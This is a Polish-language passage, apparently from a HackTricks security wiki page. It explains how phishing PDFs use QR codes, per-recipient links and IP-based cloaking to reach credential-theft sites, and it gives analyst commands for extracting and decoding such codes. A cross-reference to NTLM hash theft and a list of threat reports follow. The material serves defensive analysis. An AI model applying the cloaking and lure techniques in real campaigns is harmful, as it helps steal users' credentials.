Plik PDF nie musi wykorzystywać luki, by być przydatny. W najnowszych kampaniach w wyglądającym niewinnie dokumencie umieszcza się **kod QR lub zwykły link** , przenosi sesję przeglądarki poza kontrolę poczty i personalizuje stronę docelową, dodając do niej adres odbiorcy. Microsoft opisał pliki PDF z 2025 roku, w których adresy URL kodów QR były unikatowe dla każdego odbiorcy i prowadziły do infrastruktury wyłudzającej dane logowania RaccoonO365; równoległy łańcuch wykorzystywał filtrowanie według adresu IP i środowiska, aby wybranym użytkownikom zwracać ścieżkę JavaScript/MSI, a skanerom lub niedozwolonym klientom — nieszkodliwy plik PDF.<sup>[[10]](#references)</sup>

Analizuj zarówno działania wykonywane przez pliki PDF, jak i wyrenderowane kody QR. Kod QR może być narysowany wektorowo, a nie zapisany jako obraz możliwy do wyodrębnienia, dlatego rasteryzuj każdą stronę i wyodrębniaj osadzone obrazy:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Sprawdzaj zdekodowane adresy docelowe i przekierowania z odizolowanego systemu analitycznego, nie logując się. Przydatne cechy do wyszukiwania obejmują pliki PDF zawierające wyłącznie kod QR i niemal pustą treść wiadomości, adres e-mail odbiorcy umieszczony w parametrze zapytania, kilka przekierowań przez renomowane serwisy hostingowe oraz różną zawartość zwracaną zależnie od adresu IP, geolokalizacji, plików cookie, strony odsyłającej lub agenta użytkownika. Porównuj żądania w kontrolowanych profilach, ponieważ pojedyncze pobranie w piaskownicy może zwrócić tylko przynętę.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Pliki systemu Windows służące do wykradania skrótów NTLM

Zobacz stronę o **miejscach służących do wykradania danych logowania NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HTB Job – makro LibreOffice → webshell IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – kampania ZipLine: zaawansowany atak phishingowy wymierzony w amerykańskie firmy](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – złośliwe oprogramowanie à la Mode: śledzenie technik grupy Dropping Elephant w łańcuchu loadera nawiązującym do Chin](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Przejęcie TypeLib – nowa technika utrwalania w COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – loader PhantomVAI dostarcza różne rodzaje wykradaczy informacji](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – steganografia (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – podmiana zawartości procesu (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – wykonywanie przez proxy za pomocą zaufanych narzędzi deweloperskich: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: konsola Microsoft Management Console używana do uzyskiwania początkowego dostępu i unikania wykrycia](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog Microsoft Security – cyberprzestępcy wykorzystują sezon rozliczeń podatkowych do prowadzenia kampanii phishingowych o tematyce podatkowej](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – łańcuch dostarczania UAT-11587 i backdoor Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs – BITTER rozszerza swój arsenał o PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn – polecenie ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS – Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn – typ akcji niestandardowej 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn — opcje przetwarzania zwracanych wartości akcji niestandardowych](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin — Gorbag: Orkowie na granicy (opracowanie)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research — Gorbag: Orkowie na granicy pozyskujący informacje wywiadowcze z Ukrainy](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
